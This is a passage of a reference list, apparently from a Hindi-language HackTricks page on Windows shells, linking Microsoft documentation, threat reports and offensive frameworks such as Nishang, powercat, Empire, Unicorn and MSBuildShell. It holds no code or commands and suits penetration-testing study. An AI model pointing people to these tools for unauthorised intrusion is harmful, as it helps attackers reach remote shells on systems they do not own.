- [15] [sbd | Kali Linux टूल्स](https://www.kali.org/tools/sbd/)
- [16] [MSBuildShell](https://github.com/Cn33liz/MSBuildShell)
- [17] [कंपाइलर विकल्प – भाषा सुविधा के नियम (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/language)
- [18] [कंपाइलर विकल्प – आउटपुट विकल्प (Microsoft Learn)](https://learn.microsoft.com/en-us/dotnet/csharp/language-reference/compiler-options/output)
- [19] [Nishang](https://github.com/samratashok/nishang)
- [20] [Invoke-WebRequest (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/Microsoft.PowerShell.Utility/Invoke-WebRequest?view=powershell-5.1)
- [21] [Invoke-Expression (Microsoft Learn)](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/invoke-expression?view=powershell-7.5)
- [22] [powercat](https://github.com/besimorhino/powercat)
- [23] [Empire (संग्रहित रिपॉज़िटरी)](https://github.com/EmpireProject/Empire)
- [24] [Unicorn](https://github.com/trustedsec/unicorn)
- [25] [WinPwn](https://github.com/SecureThisShit/WinPwn)
- [26] [Empire Wiki](https://bc-security.gitbook.io/empire-wiki/)
- [27] [multi_generate_agent | एम्पायर विकि](https://bc-security.gitbook.io/empire-wiki/stagers/multi_generate_agent)
- [28] [Unit 42 - Blinder Tunnel अभियान ने इराकी बुनियादी ढाँचे को निशाना बनाया](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)
- [29] [Microsoft Learn - UsingTask तत्व (MSBuild)](https://learn.microsoft.com/en-us/visualstudio/msbuild/usingtask-element-msbuild?view=visualstudio)
- [30] [Microsoft Learn - MSBuild के लिए टास्क लिखें](https://learn.microsoft.com/en-us/visualstudio/msbuild/task-writing?view=visualstudio)
- [31] [Netskope Threat Labs - PavinLoader की नई श्रृंखला के अंदर](https://threatlabs.netskope.com/blog/2026/11/inside-pavinloader)

{{#include ../../banners/hacktricks-training.md}}
